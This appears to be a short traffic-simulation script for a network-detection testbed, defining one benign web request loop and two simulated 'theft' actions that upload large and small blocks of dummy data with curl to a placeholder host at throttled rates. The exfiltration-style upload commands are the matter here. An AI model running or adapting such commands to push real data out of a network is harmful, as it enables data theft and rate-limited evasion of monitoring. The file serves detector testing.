# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
# one large and one small theft at a steady speed (1 minute)
a benign      "for i in \$(seq 8); do curl -s -o /dev/null http://10.99.0.30/login.php; sleep 5; done"
a steal-big   "head -c 120000000 /dev/zero | curl -s --limit-rate 4M -T - http://$W/up"
a steal-small "head -c 8000000 /dev/urandom | curl -s --limit-rate 1M -T - http://$W/up"
